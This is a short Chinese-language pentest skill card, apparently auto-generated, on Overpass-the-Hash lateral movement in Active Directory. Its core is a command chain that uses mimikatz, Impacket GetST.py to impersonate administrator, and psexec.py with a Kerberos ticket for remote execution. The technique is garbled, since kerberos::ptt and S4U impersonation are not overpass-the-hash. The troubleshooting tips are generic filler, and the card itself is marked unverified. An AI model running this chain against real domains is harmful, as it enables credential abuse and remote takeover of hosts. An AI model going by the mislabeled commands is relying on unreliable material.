---
title: "Overpass-the-Hash（Kerberos）"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "overpass-the-hash,kerberos,next-gen,ad,overpass-hash,md,｜内网ad攻击·横向移动阶段｜overpass-the-hash,横向移动阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/overpass-hash.md"
---

# Overpass-the-Hash（Kerberos）

> 域：内网AD攻击 · 阶段：横向移动 · 难度：进阶
> 定位：Overpass-the-Hash（Kerberos）（横向移动阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「Overpass-the-Hash（Kerberos）」。NTLM 换 Kerberos 票据：绕 NTLM 禁用策略。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
mimikatz kerberos::ptt  # NTLM 换 TGT
GetST.py corp.local/admin:HASH -impersonate administrator 2>/dev/null
KRB5CCNAME=ticket.ccache psexec.py corp.local/admin@HOST -k -no-pass
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：overpass-hash
- 用 skill_search 检索：内网
- 用 skill_search 检索：横向移动
